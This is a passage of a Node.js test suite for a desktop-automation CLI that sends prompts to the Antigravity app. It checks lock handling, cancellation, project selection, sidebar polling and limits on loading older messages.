  assert.ok(envelope.warnings.some((warning) => /send failed: truncated/.test(warning)), envelope.warnings.join(' | '));
  const fake = context.fake();
  assert.equal(fake.sent, undefined, 'nothing sent');
  // A refusal before the press: the composer is cleared from a whole read, no Stop, no lock kept.
  assert.equal(fake.cleared, true);
  assert.ok(!names(context).includes('stop'));
  assertCleanedUp(context);
});

test('cut-off reads after Send never end the run as success and never free the lock', async () => {
  // The part read holds the run's message and part of a reply; Stop lies past the cut.
  const context = setup({ stuck: true, reply: 'partial reply', truncatedPolls: 1_000, truncatedIn: ['stop'] });
  const { envelope } = await run(context, ['--timeout', '300ms']);
  assert.equal(envelope.status, 'error');
  assert.equal(envelope.response, null);
  assert.ok(!names(context).includes('copy-reply'));
  assert.ok(envelope.warnings.some((warning) => /too large to read whole/.test(warning)), envelope.warnings.join(' | '));
  assert.ok(envelope.warnings.some((warning) => /timed out/.test(warning)));
  // Stop is pressed only from a whole read, so it was not, and the lock stays kept for the app.
  assert.notEqual(context.fake().stopped, true);
  assert.ok(envelope.warnings.some((warning) => /may still be going/.test(warning)), envelope.warnings.join(' | '));
  assert.equal(JSON.parse(readFileSync(lockFile(context), 'utf8')).app, true);
});

test('at the deadline after cut-off reads, Stop is pressed from a whole read and the lock is freed', async () => {
  const context = setup({ stuck: true, reply: 'partial reply', truncatedPolls: 1_000 });
  const { envelope } = await run(context, ['--timeout', '300ms']);
  assert.equal(envelope.status, 'error');
  assert.ok(envelope.warnings.some((warning) => /timed out.*stopped in the app/.test(warning)), envelope.warnings.join(' | '));
  assert.equal(context.fake().stopped, true);
  assertCleanedUp(context);
});

test('a run whose first reads are cut off keeps waiting and succeeds on a whole read', async () => {
  const context = setup({ runningPolls: 1, truncatedPolls: 2, reply: 'READY' });
  const { envelope } = await run(context);
  assert.equal(envelope.status, 'success', envelope.warnings.join(' | '));
  assert.equal(envelope.response, 'READY');
  assert.ok(context.fake().calls.filter((call) => call[0] === 'snapshot').length >= 4);
  assertCleanedUp(context);
});

test('an answer on a tree read cut off at the node cap presses nothing and stays approvable', async () => {
  const context = setup({ sent: true, project: 'ws', message: OWN, dialog: DIALOG, truncatedIn: ['answer'] });
  const ack = join(mkdtempSync(join(tmpdir(), 'agybird-dr-ack-')), 'job.answered-0');
  const { envelope } = await run(context, ['--resume-dialog', DIALOG.question, '--resume-title', TITLE, '--resume-marker', NONCE, '--resume-ack', ack]);
  assert.equal(envelope.status, 'error');
  assert.ok(envelope.warnings.some((warning) => /answer failed: truncated/.test(warning)), envelope.warnings.join(' | '));
  assert.equal(context.fake().answered, undefined);
  assert.equal(existsSync(ack), false, 'a refusal before any press leaves the request approvable');
  assert.ok(!names(context).includes('stop'));
  assert.equal(existsSync(lockFile(context)), false);
});

// A lock kept for an app task by a run that is gone (its pid is not running).
const appLock = (context, expiresAt) => writeFileSync(lockFile(context), JSON.stringify({ pid: 999999999, expiresAt, app: true, conversation: TITLE, marker: NONCE }));

test('a cut-off read is never idle evidence that frees a kept app lock', async () => {
  // The kept conversation still runs; its Stop lies past the cut.
  const context = setup({ earlier: { title: TITLE, running: true, message: OWN }, truncatedIn: ['snapshot'] });
  appLock(context, Date.now() - 1);
  const { envelope } = await run(context);
  assert.equal(envelope.evidence.blocked_reason, 'locked', envelope.warnings.join(' | '));
  assert.ok(!names(context).includes('send'));
  assert.equal(JSON.parse(readFileSync(lockFile(context), 'utf8')).app, true);
});

test('a kept app lock past its time still refuses a run while its conversation shows a run', async () => {
  const context = setup({ earlier: { title: TITLE, running: true, message: OWN } });
  appLock(context, Date.now() - 1);
  const { envelope } = await run(context);
  assert.equal(envelope.evidence.blocked_reason, 'locked');
  assert.ok(envelope.warnings.some((warning) => warning.includes(lockFile(context))), envelope.warnings.join(' | '));
  assert.ok(!names(context).includes('send'));
  assert.equal(JSON.parse(readFileSync(lockFile(context), 'utf8')).app, true);
});

test('a kept app lock is released once the app shows its conversation with no run', async () => {
  const context = setup({ earlier: { title: TITLE, running: false, message: OWN } });
  appLock(context, Date.now() + 60 * 60_000);
  const { envelope } = await run(context);
  assert.equal(envelope.status, 'success', JSON.stringify(envelope.warnings));
  assertCleanedUp(context);
  // Another conversation on screen is no evidence either way.
  const other = setup({ earlier: { title: 'Other Chat - ws - Antigravity', running: false } });
  appLock(other, Date.now() - 1);
  assert.equal((await run(other)).envelope.evidence.blocked_reason, 'locked');
  // Nor is a namesake: the lock's title, without its run's own message.
  const namesake = setup({ earlier: { title: TITLE, running: false, message: 'Another task of the user.' } });
  appLock(namesake, Date.now() - 1);
  assert.equal((await run(namesake)).envelope.evidence.blocked_reason, 'locked');
});

test('a stalled Stop finds the app lock already kept, and cleanup ends on its own within the grace', { skip: process.platform === 'win32' }, async () => {
  const context = setup({ stuck: true, delays: { stop: 60_000 } });
  const { child, done } = start(context);
  while (!names(context).includes('send') || !names(context).slice(names(context).indexOf('send') + 1).includes('snapshot')) await new Promise((resolve) => setTimeout(resolve, 20));
  const started = Date.now();
  child.kill('SIGTERM');
  await waitFor(context, 'stop');
  // Were the runner killed now, while Stop stalls, the lock must already say the app may run.
  const kept = JSON.parse(readFileSync(lockFile(context), 'utf8'));
  assert.equal(kept.app, true);
  assert.equal(kept.conversation, TITLE);
  const { envelope } = await done;
  assert.ok(Date.now() - started < 12_000, `cleanup took ${Date.now() - started} ms`);
  assert.ok(envelope.warnings.some((warning) => /may still be going/.test(warning)));
  assert.equal(JSON.parse(readFileSync(lockFile(context), 'utf8')).app, true);
  assert.equal(context.fake().clipboard, 'user clipboard');
  assert.equal(context.fake().frontmost, 'com.example.host');
});

// Antigravity 2.36 opens a new conversation from one New Conversation link and
// picks the project in the composer's project picker, among near-names.
const NEAR_NAMES = ['ws-wt-agy', 'pin-ws-0-4-5', 'ws', 'ws-codex-task-2'];

test('on 2.36 the run picks the exact project in the new conversation\'s picker and returns the reply', async () => {
  const context = setup({ version: '2.36.0', runningPolls: 2, reply: 'READY', pickerCurrent: 'studio', pickerProjects: NEAR_NAMES });
  const { envelope } = await run(context);
  assert.equal(envelope.status, 'success', JSON.stringify(envelope.warnings));
  assert.equal(envelope.response, 'READY');
  assert.equal(envelope.evidence.app_version, '2.36.0');
  const fake = context.fake();
  assert.deepEqual(fake.pressed, ['New Conversation', 'Select project, current: studio', 'Search Projects = ws', 'ws Project Settings']);
  assert.equal(fake.project, 'ws');
  // Where the agent runs, the branch, the model and the preset are never changed.
  assert.equal(fake.location ?? 'This Computer', 'This Computer');
  assert.equal(fake.branch ?? 'main', 'main');
  assert.equal(fake.model, 'Gemini 3.8 Flash Medium');
  assert.equal(fake.preset, 'Request Review');
  assertCleanedUp(context);
});

test('on 2.36 a picker already on the project is left as it is', async () => {
  const context = setup({ version: '2.36.0', pickerCurrent: 'ws', pickerProjects: NEAR_NAMES });
  assert.equal((await run(context)).envelope.status, 'success');
  assert.deepEqual(context.fake().pressed, ['New Conversation']);
});

test('on 2.36 the run fails closed, before any paste, unless the picker ends on the exact project on this computer', async () => {
  const cases = [
    [{ pickerProjects: ['ws-wt-agy', 'pin-ws-0-4-5'] }, /not_found: project ws/],
    [{ location: 'Cloud' }, /not_local: the agent runs on Cloud/],
    [{ pickerNoop: true }, /project_unchanged/],
    [{ newConversationLinks: 2 }, /several_controls: New Conversation/],
    [{ newConversationLinks: 0 }, /not_found: New Conversation/],
    [{ locationAfterOpen: 'Cloud' }, /would run the agent on "Cloud"/],
  ];
  for (const [state, pattern] of cases) {
    const context = setup({ version: '2.36.0', pickerCurrent: 'studio', pickerProjects: NEAR_NAMES, ...state });
    const { envelope } = await run(context);
    assert.equal(envelope.status, 'error', JSON.stringify(state));
    assert.ok(envelope.warnings.some((warning) => pattern.test(warning)), `${JSON.stringify(state)}: ${JSON.stringify(envelope.warnings)}`);
    const order = names(context);
    assert.ok(!order.includes('paste-input') && !order.includes('send') && !order.includes('clipboard-set'), JSON.stringify(state));
    assertCleanedUp(context);
  }
});

test('on 2.36 a run past its deadline presses the conversation\'s Cancel', async () => {
  const context = setup({ version: '2.36.0', pickerProjects: NEAR_NAMES, stuck: true });
  const { envelope } = await run(context, ['--timeout', '300ms']);
  assert.equal(envelope.status, 'error');
  assert.ok(names(context).includes('stop'));
  assert.equal(context.fake().stopped, true);
  assertCleanedUp(context);
});

// Antigravity 2.36 titles a new conversation with the prompt's first line,
// then renames it a few seconds later. The run's marker, not the title, is
// what identifies its conversation.
test('a conversation the app renames after Send is followed while it shows the run\'s own message', async () => {
  const context = setup({ version: '2.36.0', pickerProjects: ['ws'], runningPolls: 3, reply: 'READY', renameAfter: 1, renamed: 'Agybird CLI Ready Check' });
  const { envelope } = await run(context);
  assert.equal(envelope.status, 'success', JSON.stringify(envelope.warnings));
  assert.equal(envelope.response, 'READY');
  assert.equal(envelope.evidence.conversation_title, 'Agybird CLI Ready Check - ws - Antigravity');
  const copy = context.fake().calls.find((call) => call[0] === 'copy-reply');
  assert.equal(copy[1], 'Agybird CLI Ready Check - ws - Antigravity');
  assertCleanedUp(context);
});

test('a rename into another project, or without the run\'s own message, still ends the run unread', async () => {
  for (const state of [{ renamedProject: 'other' }, { renamedMessage: 'Another task of the user.' }]) {
    const context = setup({ version: '2.36.0', pickerProjects: ['ws'], runningPolls: 5, renameAfter: 1, renamed: 'Agybird CLI Ready Check', ...state });
    const { envelope } = await run(context);
    assert.equal(envelope.status, 'error', JSON.stringify(state));
    assert.ok(envelope.warnings.some((warning) => /another conversation|does not include the run's own message/.test(warning)), JSON.stringify(envelope.warnings));
    assert.ok(!names(context).includes('stop') && !names(context).includes('copy-reply'), JSON.stringify(state));
  }
});

test('a kept app lock is released once the app shows its renamed conversation with no run', async () => {
  const context = setup({ earlier: { title: 'Agybird CLI Ready Check - ws - Antigravity', running: false, message: OWN } });
  appLock(context, Date.now() + 60 * 60_000);
  const { envelope } = await run(context);
  assert.equal(envelope.status, 'success', JSON.stringify(envelope.warnings));
  assertCleanedUp(context);
  // Renamed and still running holds the lock.
  const going = setup({ earlier: { title: 'Agybird CLI Ready Check - ws - Antigravity', running: true, message: OWN } });
  appLock(going, Date.now() - 1);
  assert.equal((await run(going)).envelope.evidence.blocked_reason, 'locked');
});

test('on 2.36 a switch to a titled conversation while the project menu is open searches and presses nothing there', async () => {
  const context = setup({ version: '2.36.0', pickerCurrent: 'studio', pickerProjects: NEAR_NAMES, titleWhileMenuOpen: 'Other Chat - ws - Antigravity' });
  const { envelope } = await run(context);
  assert.equal(envelope.status, 'error');
  assert.ok(envelope.warnings.some((warning) => /other_conversation/.test(warning)), JSON.stringify(envelope.warnings));
  assert.deepEqual(context.fake().pressed, ['New Conversation', 'Select project, current: studio']);
  assert.ok(!names(context).includes('paste-input'));
  assertCleanedUp(context);
});

test('on 2.36 a marker in a sidebar title neither follows a rename into another conversation nor frees a kept lock', async () => {
  const marked = setup({ version: '2.36.0', pickerProjects: ['ws'], runningPolls: 5, renameAfter: 1, renamed: 'Agybird CLI Ready Check', renamedMessage: 'Another task of the user.', sidebarExtra: 'MARKER' });
  const { envelope } = await run(marked);
  assert.equal(envelope.status, 'error', JSON.stringify(envelope.warnings));
  assert.ok(!names(marked).includes('copy-reply') && !names(marked).includes('stop'));
  const kept = setup({ version: '2.36.0', earlier: { title: 'Agybird CLI Ready Check - ws - Antigravity', running: false, message: 'Another task of the user.' }, sidebarExtra: OWN });
  appLock(kept, Date.now() + 60 * 60_000);
  assert.equal((await run(kept)).envelope.evidence.blocked_reason, 'locked');
});

// Runs that wait with the app free (docs/specs/desktop-sessions.md, B1–B5, C4).
const sidebarReads = (context) => names(context).filter((name) => name === 'sidebar-state').length;
const settled = (state, options) => {
  const context = setup(state, options);
  context.env.AGYBIRD_DESKTOP_SETTLE_MS = '0';
  return context;
};

test('once its title settles, a run waits on its sidebar row with the app lock released', async () => {
  const context = settled({ runningPolls: 6, reply: 'READY', delays: { 'sidebar-state': 120 } });
  const { done } = start(context);
  while (sidebarReads(context) < 3) await new Promise((resolve) => setTimeout(resolve, 20));
  assert.equal(existsSync(lockFile(context)), false, 'no lock while the agent works');
  const { envelope } = await done;
  assert.equal(envelope.status, 'success', envelope.warnings.join(' | '));
  assert.equal(envelope.response, 'READY');
  const order = names(context);
  assert.ok(order.indexOf('open-row') > order.indexOf('send'), 'the conversation was opened from the sidebar for the result');
  assert.ok(order.indexOf('copy-reply') > order.indexOf('open-row'));
  assertCleanedUp(context);
});

test('a run whose app another run took meanwhile waits for it, then reads its own result', async () => {
  const context = settled({ runningPolls: 8, reply: 'READY' });
  const { done } = start(context);
  while (sidebarReads(context) < 2 || existsSync(lockFile(context))) await new Promise((resolve) => setTimeout(resolve, 20));
  // A run of an older version takes the free app and holds it for its turn.
  const holder = spawn(process.execPath, ['-e', 'setTimeout(() => {}, 2500)']);
  writeFileSync(lockFile(context), JSON.stringify({ pid: holder.pid, expiresAt: Date.now() + 60_000 }));
  const { envelope } = await done;
  assert.equal(envelope.status, 'success', envelope.warnings.join(' | '));
  assert.equal(envelope.response, 'READY');
  assertCleanedUp(context);
});

test('a sixth desktop run is refused before it touches the app', async () => {
  const context = setup();
  const runs = join(context.stateDir, 'desktop-runs');
  mkdirSync(runs, { recursive: true });
  for (let n = 0; n < 5; n += 1) writeFileSync(join(runs, `run${n}.json`), JSON.stringify({ pid: process.pid, marker: `run${n}` }));
  const { envelope } = await run(context);
  assert.equal(envelope.status, 'blocked');
  assert.equal(envelope.evidence.blocked_reason, 'too_many_runs');
  for (const name of ['front', 'clipboard-get', 'new-conversation']) assert.ok(!names(context).includes(name), `no ${name}`);
  assert.equal(existsSync(lockFile(context)), false);
});

test('a run record of a process that is gone is removed, and a run removes its own', async () => {
  const context = setup({ runningPolls: 1 });
  const runs = join(context.stateDir, 'desktop-runs');
  mkdirSync(runs, { recursive: true });
  for (let n = 0; n < 5; n += 1) writeFileSync(join(runs, `gone${n}.json`), JSON.stringify({ pid: 999999, marker: `gone${n}` }));
  // Not records: a part written by a run killed while writing, and Finder's file.
  writeFileSync(join(runs, 'part.json'), '{"pid": 12');
  writeFileSync(join(runs, '.DS_Store'), 'x');
  const { envelope } = await run(context);
  assert.equal(envelope.status, 'success', envelope.warnings.join(' | '));
  assert.deepEqual(readdirSync(runs).sort(), ['.DS_Store', 'part.json']);
});

test('a gone run whose task the app may still run keeps its place until the sidebar shows it Idle', async () => {
  const runs = (context) => join(context.stateDir, 'desktop-runs');
  const keptRecords = (context, title) => {
    mkdirSync(runs(context), { recursive: true });
    for (let n = 0; n < 5; n += 1) writeFileSync(join(runs(context), `kept${n}.json`), JSON.stringify({ pid: 999999, marker: `kept${n}`, project: 'ws', title, app: true }));
  };
  // Its conversation is not in the sidebar: the places stay taken.
  const going = setup({ runningPolls: 1 });
  keptRecords(going, 'Gone Task - ws - Antigravity');
  const refused = (await run(going)).envelope;
  assert.equal(refused.evidence.blocked_reason, 'too_many_runs');
  assert.ok(refused.warnings.some((warning) => /5 of them ended without stopping their task/.test(warning)), JSON.stringify(refused.warnings));
  assert.equal(readdirSync(runs(going)).length, 5);
  // The sidebar shows the kept conversation alone and Idle: the records go.
  const done = setup({ runningPolls: 1, sidebarRows: { 'Gone Task|ws': ['Idle'] } });
  keptRecords(done, 'Gone Task - ws - Antigravity');
  const { envelope } = await run(done);
  assert.equal(envelope.status, 'success', envelope.warnings.join(' | '));
  assert.equal(readdirSync(runs(done)).length, 0);
});

test('an interim message while the sidebar still shows the turn In Progress is never returned', async () => {
  const context = setup({ runningPolls: 0, sidebarLag: 3, reply: 'FINAL' });
  const { envelope } = await run(context);
  assert.equal(envelope.status, 'success');
  const order = names(context);
  assert.ok(order.slice(0, order.indexOf('copy-reply')).filter((name) => name === 'sidebar-state').length >= 4, 'waited for the sidebar to show it Idle');
});

test('a run cancelled while it waits takes the app back and presses Stop in its own conversation', { skip: process.platform === 'win32' }, async () => {
  const context = settled({ stuck: true });
  const { child, done } = start(context);
  while (sidebarReads(context) < 3) await new Promise((resolve) => setTimeout(resolve, 20));
  child.kill('SIGTERM');
  const { envelope } = await done;
  assert.equal(envelope.status, 'error');
  const order = names(context);
  assert.ok(order.lastIndexOf('open-row') < order.lastIndexOf('stop'), 'opened, then Stop');
  assert.equal(context.fake().stopped, true);
  assert.equal(existsSync(lockFile(context)), false);
});

test('a conversation opened from the sidebar is read again until the view has switched', async () => {
  const context = setup({ sent: true, project: 'ws', message: OWN, dialog: DIALOG, runningPolls: 1, reply: 'done', shownElsewhere: 'Other Chat', openRowLag: 2 });
  const { envelope } = await run(context, ['--resume-dialog', DIALOG.question, '--resume-title', TITLE, '--resume-marker', NONCE]);
  assert.equal(envelope.status, 'success', JSON.stringify(envelope.warnings));
  assert.equal(context.fake().opened, 1, 'one press, then reads');
});

test('a kept app lock is freed when the sidebar shows its conversation alone and Idle while another one is on screen', async () => {
  const kept = (context, extra = {}) => writeFileSync(lockFile(context), JSON.stringify({ pid: 999999999, expiresAt: Date.now() + 60 * 60_000, app: true, conversation: 'Gone Task - ws - Antigravity', marker: NONCE, project: 'ws', ...extra }));
  const context = setup({ runningPolls: 1, sidebarRows: { 'Gone Task|ws': ['Idle'] } });
  kept(context);
  const { envelope } = await run(context);
  assert.equal(envelope.status, 'success', envelope.warnings.join(' | '));
  const busy = setup({ runningPolls: 1, sidebarRows: { 'Gone Task|ws': ['In Progress'] } });
  kept(busy);
  assert.equal((await run(busy)).envelope.evidence.blocked_reason, 'locked');
  // A lock that did not record its project is left to the screen or the user.
  const unnamed = setup({ runningPolls: 1, sidebarRows: { 'Gone Task|ws': ['Idle'] } });
  kept(unnamed, { project: undefined });
  assert.equal((await run(unnamed)).envelope.evidence.blocked_reason, 'locked');
  // The kept conversation on screen, still running: the sidebar is never asked.
  const running = setup({ runningPolls: 1, earlier: { title: 'Gone Task - ws - Antigravity', running: true, message: OWN }, sidebarRows: { 'Gone Task|ws': ['Idle'] } });
  kept(running);
  assert.equal((await run(running)).envelope.evidence.blocked_reason, 'locked');
  assert.ok(!names(running).includes('sidebar-state'));
});

test('a run whose row leaves the sidebar while it waits ends after 3 reads, and the lock does not stay', async () => {
  const context = settled({ stuck: true, sidebarMissingAfter: 2 });
  const { envelope } = await run(context);
  assert.equal(envelope.status, 'error');
  assert.ok(envelope.warnings.some((warning) => /did not list the run's conversation/.test(warning)), JSON.stringify(envelope.warnings));
  const order = names(context);
  assert.ok(!order.slice(order.indexOf('send')).includes('open-row'), 'no row to open');
  // The app was taken back without waiting on its own lock, and Stop went only to its own conversation.
  assert.equal(context.fake().stopped, true);
  assert.equal(existsSync(lockFile(context)), false);
});

test('a cancel while it waits ends within the companion grace even when the row hangs', { skip: process.platform === 'win32' }, async () => {
  const context = settled({ stuck: true, delays: { 'open-row': 30_000 } });
  const { child, done } = start(context);
  while (sidebarReads(context) < 3) await new Promise((resolve) => setTimeout(resolve, 20));
  const signalled = Date.now();
  child.kill('SIGTERM');
  const { envelope } = await done;
  assert.ok(Date.now() - signalled < 18_000, `ended ${Date.now() - signalled} ms after the signal`);
  assert.equal(envelope.status, 'error');
});

test('a sidebar read that fails decides nothing about the end of the turn', async () => {
  const context = setup({ runningPolls: 0, sidebarErrors: 2, reply: 'FINAL' });
  const { envelope } = await run(context);
  assert.equal(envelope.status, 'success', envelope.warnings.join(' | '));
  const order = names(context);
  assert.ok(order.slice(0, order.indexOf('copy-reply')).filter((name) => name === 'sidebar-state').length >= 3);
});

test('a resumed approval opens its conversation from the sidebar when another one is on screen', async () => {
  const context = setup({ sent: true, project: 'ws', message: OWN, dialog: DIALOG, runningPolls: 1, reply: 'done', shownElsewhere: 'Other Chat' });
  const { envelope } = await run(context, ['--resume-dialog', DIALOG.question, '--resume-title', TITLE, '--resume-marker', NONCE]);
  assert.equal(envelope.status, 'success', JSON.stringify(envelope.warnings));
  const order = names(context);
  assert.ok(order.indexOf('open-row') >= 0 && order.indexOf('open-row') < order.indexOf('answer'));
});

test('on a sidebar with no status groups (2.38), the evidence that frees a kept app lock also removes that run\'s record', async () => {
  const runs = (context) => join(context.stateDir, 'desktop-runs');
  const records = (context, kept) => {
    mkdirSync(runs(context), { recursive: true });
    for (let n = 0; n < 4; n += 1) writeFileSync(join(runs(context), `kept${n}.json`), JSON.stringify({ pid: 999999, marker: `kept${n}`, project: 'ws', title: 'Gone Task - ws - Antigravity', app: true }));
    writeFileSync(join(runs(context), `${NONCE}.json`), JSON.stringify({ pid: 999999999, marker: NONCE, project: 'ws', title: TITLE, app: true, ...kept }));
  };
  // The record of the run that kept the lock goes, so a fifth place is free.
  const context = setup({ earlier: { title: TITLE, running: false, message: OWN }, sidebarUngrouped: true });
  appLock(context, Date.now() + 60 * 60_000);
  records(context, {});
  const { envelope } = await run(context);
  assert.equal(envelope.status, 'success', envelope.warnings.join(' | '));
  assert.deepEqual(readdirSync(runs(context)).sort(), ['kept0.json', 'kept1.json', 'kept2.json', 'kept3.json']);
  // A record with the same marker but another pid is not that run's.
  const other = setup({ earlier: { title: TITLE, running: false, message: OWN }, sidebarUngrouped: true });
  appLock(other, Date.now() + 60 * 60_000);
  records(other, { pid: 999998 });
  assert.equal((await run(other)).envelope.evidence.blocked_reason, 'too_many_runs');
  assert.equal(readdirSync(runs(other)).length, 5);
});

test('the whole recovery path neither follows a linked record nor stalls on a FIFO in the runs folder', { skip: process.platform === 'win32', timeout: 60_000 }, async () => {
  const context = setup({ earlier: { title: TITLE, running: false, message: OWN }, sidebarUngrouped: true });
  appLock(context, Date.now() + 60 * 60_000);
  const runs = join(context.stateDir, 'desktop-runs');
  mkdirSync(runs, { recursive: true });
  writeFileSync(join(runs, `${NONCE}.json`), JSON.stringify({ pid: 999999999, marker: NONCE, project: 'ws', title: TITLE, app: true }));
  // A link to a record of a gone run elsewhere (a scan that follows it would
  // remove or count it), and a FIFO no one writes to (one that opens it stalls).
  const outside = join(mkdtempSync(join(tmpdir(), 'agybird-dr-outside-')), 'target.json');
  const target = JSON.stringify({ pid: 999999, marker: 'outside', project: 'ws', title: 'Gone Task - ws - Antigravity' });
  writeFileSync(outside, target);
  symlinkSync(outside, join(runs, 'linked.json'));
  assert.equal(spawnSync('mkfifo', [join(runs, 'pipe.json')]).status, 0);
  const { envelope } = await run(context);
  assert.equal(envelope.status, 'success', envelope.warnings.join(' | '));
  assert.deepEqual(readdirSync(runs).sort(), ['linked.json', 'pipe.json']);
  assert.equal(readFileSync(outside, 'utf8'), target);
});

test('a sidebar with no status groups keeps the run on screen with the app lock held', async () => {
  const context = settled({ runningPolls: 3, sidebarUngrouped: true });
  const { envelope } = await run(context);
  assert.equal(envelope.status, 'success', envelope.warnings.join(' | '));
  assert.ok(!names(context).includes('open-row'));
});

test('a run that finds the app lock held by a live run acting in phases waits for it', async () => {
  const context = setup({ runningPolls: 1 });
  const runs = join(context.stateDir, 'desktop-runs');
  mkdirSync(runs, { recursive: true });
  const holder = spawn(process.execPath, ['-e', 'setTimeout(() => {}, 1500)']);
  writeFileSync(join(runs, 'other.json'), JSON.stringify({ pid: holder.pid, marker: 'other' }));
  writeFileSync(lockFile(context), JSON.stringify({ pid: holder.pid, expiresAt: Date.now() + 60_000, runs: true }));
  const started = Date.now();
  const { envelope } = await run(context);
  assert.equal(envelope.status, 'success', envelope.warnings.join(' | '));
  assert.ok(Date.now() - started >= 1_000, 'it waited for the other run');
});

// A long turn: the app shows only its last 50 steps, and the run's own message
// lies before them until "Load older messages" is pressed.
test('a run whose own message the app has not loaded loads older messages before it reads or presses', async () => {
  const onScreen = setup({ runningPolls: 2, reply: 'READY', olderHidden: 2 });
  const first = await run(onScreen);
  assert.equal(first.envelope.status, 'success', first.envelope.warnings.join(' | '));
  assert.equal(onScreen.fake().olderPresses, 2);
  const detached = settled({ runningPolls: 4, reply: 'READY', olderHidden: 3 });
  const second = await run(detached);
  assert.equal(second.envelope.status, 'success', second.envelope.warnings.join(' | '));
  assert.ok(names(detached).includes('open-row'));
  assert.equal(detached.fake().olderPresses, 3);
  for (const context of [onScreen, detached]) assertCleanedUp(context);
});

test('older messages are loaded at most 8 times per conversation opened, and a run that never finds its message reads nothing', async () => {
  const context = settled({ runningPolls: 3, reply: 'READY', olderHidden: 40 });
  const { envelope } = await run(context);
  assert.equal(envelope.status, 'error');
  assert.ok(!names(context).includes('copy-reply'));
  // At most 8 while opening the row, and 8 more before Stop.
  assert.ok(context.fake().olderPresses <= 16, `${context.fake().olderPresses} presses`);
});

test('each opening of the conversation from its row gets a fresh budget of 8 Load older presses', async () => {
  // A resumed approval opens its row and needs all 8 presses; after the answer
  // the run detaches, and its second opening needs 8 again.
  const context = settled({ sent: true, project: 'ws', message: OWN, dialog: DIALOG, runningPolls: 3, reply: 'done', olderHidden: 8, olderAfterAnswer: 8 });
  const { envelope } = await run(context, ['--resume-dialog', DIALOG.question, '--resume-title', TITLE, '--resume-marker', NONCE]);
  assert.equal(envelope.status, 'success', envelope.warnings.join(' | '));
  assert.equal(envelope.response, 'done');
  assert.equal(names(context).filter((name) => name === 'open-row').length, 2, 'two openings');
  assert.equal(context.fake().olderPresses, 16, '8 in each opening');
});

test('a cancel after the polls have spent their 8 Load older presses still presses 8 before Stop', { skip: process.platform === 'win32' }, async () => {
  // The first poll on screen spends all 8; the run's own message needs 8 more.
  const context = setup({ stuck: true, olderHidden: 16 });
  context.env.AGYBIRD_DESKTOP_POLL_MS = '1000';
  context.env.AGYBIRD_DESKTOP_SETTLE_MS = '3600000';
  const { child, done } = start(context);
  while (!(context.fake().olderPresses >= 8)) await new Promise((resolve) => setTimeout(resolve, 20));
  child.kill('SIGTERM');
  const { envelope } = await done;
  assert.equal(envelope.status, 'error');
  assert.equal(context.fake().olderPresses, 16, '8 by the polls, 8 before Stop');
  assert.equal(context.fake().stopped, true, envelope.warnings.join(' | '));
});

test('a resumed approval with no row to open shares one budget of 8 with the polls after it', async () => {
  // The resume read presses 5; the turn later hides the message 4 presses
  // back, and the polls have only the 3 left.
  const context = setup({ sent: true, project: 'ws', message: OWN, dialog: DIALOG, runningPolls: 20, reply: 'done', sidebarUngrouped: true, olderHidden: 5, olderRehide: { after: 7, hidden: 4 } });
  const { envelope } = await run(context, ['--resume-dialog', DIALOG.question, '--resume-title', TITLE, '--resume-marker', NONCE]);
  assert.equal(envelope.status, 'error');
  assert.ok(!names(context).includes('open-row'));
  assert.equal(context.fake().olderPresses, 8, 'the resume read and the polls pressed 8 times in all');
});

test('a turn on a sidebar without status groups loads older messages again when they are hidden part-way through', async () => {
  // The first poll redraws without the run's message while every message is
  // loaded, so Load older finds nothing to press; later the turn has grown so
  // that the message needs 2 presses again.
  const context = settled({ runningPolls: 8, reply: 'READY', sidebarUngrouped: true, unmarkedReads: 1, olderRehide: { after: 3, hidden: 2 } });
  const { envelope } = await run(context);
  assert.equal(envelope.status, 'success', envelope.warnings.join(' | '));
  const order = names(context);
  assert.ok(!order.includes('open-row'));
  assert.ok(order.filter((name) => name === 'load-older').length >= 3, `one read found nothing to load, then two presses: ${order.join(',')}`);
  assert.equal(context.fake().olderPresses, 2);
  assertCleanedUp(context);
});

test('the polls on screen share one budget of 8 Load older presses', async () => {
  // A settle longer than the run keeps it from detaching, so every poll reads
  // on screen; the run's own message never shows, so each of the three polls would press.
  const context = setup({ stuck: true, olderHidden: 99 });
  context.env.AGYBIRD_DESKTOP_SETTLE_MS = '3600000';
  const { envelope } = await run(context);
  assert.equal(envelope.status, 'error');
  const order = names(context);
  const polls = order.slice(order.indexOf('send') + 1);
  assert.ok(polls.filter((name) => name === 'snapshot').length >= 11, `three polls read the conversation: ${order.join(',')}`);
  assert.equal(context.fake().olderPresses, 8, 'the polls pressed 8 times in all');
  // Three reads without the run's own message end it with nothing pressed, Stop included.
  assert.ok(!order.includes('stop'));
});

test('a cancel that lands inside the Send call keeps the lock and presses nothing in the untitled conversation', { skip: process.platform === 'win32' }, async () => {
  const context = setup({ stuck: true, delays: { send: 30_000 } });
  const { child, done } = start(context);
  while (!names(context).includes('send')) await new Promise((resolve) => setTimeout(resolve, 20));
  child.kill('SIGTERM');
  const { envelope } = await done;
  assert.equal(envelope.status, 'error');
  const order = names(context);
  const after = order.slice(order.indexOf('send') + 1);
  assert.ok(!after.includes('load-older'), `nothing loaded: ${after.join(', ')}`);
  assert.notEqual(context.fake().stopped, true, 'Stop was not pressed');
  assert.ok(envelope.warnings.some((warning) => /Stop could not be pressed/.test(warning)), envelope.warnings.join(' | '));
  const kept = JSON.parse(readFileSync(lockFile(context), 'utf8'));
  assert.equal(kept.app, true, 'the lock stays kept for the app');
});

test('a cancel on screen loads older messages before it presses Stop in its own conversation', { skip: process.platform === 'win32' }, async () => {
  // Polls far apart, so the signal comes before any poll has loaded them.
  const context = setup({ stuck: true, olderHidden: 2 });
  context.env.AGYBIRD_DESKTOP_POLL_MS = '5000';
  const { child, done } = start(context);
  // The signal waits until the runner has bound its conversation from Send's
  // answer (marked on the lock): the fake reports `sent` before that answer
  // reaches the runner, and a cancel inside the Send call has no title to load in.
  const bound = () => {
    try {
      return JSON.parse(readFileSync(lockFile(context), 'utf8')).conversation === TITLE;
    } catch {
      return false;
    }
  };
  while (!bound()) await new Promise((resolve) => setTimeout(resolve, 20));
  assert.equal(context.fake().olderPresses, undefined, 'nothing loaded before the signal');
  child.kill('SIGTERM');
  const { envelope } = await done;
  assert.equal(envelope.status, 'error');
  assert.equal(context.fake().olderPresses, 2, 'loaded on the way out');
  assert.equal(context.fake().stopped, true, envelope.warnings.join(' | '));
});

test('a kept lock whose long conversation is on screen idle is freed by the sidebar, with nothing pressed', async () => {
  const context = setup({ runningPolls: 1, earlier: { title: 'Gone Task - ws - Antigravity', running: false, message: OWN }, olderHidden: 99, sidebarRows: { 'Gone Task|ws': ['Idle'] } });
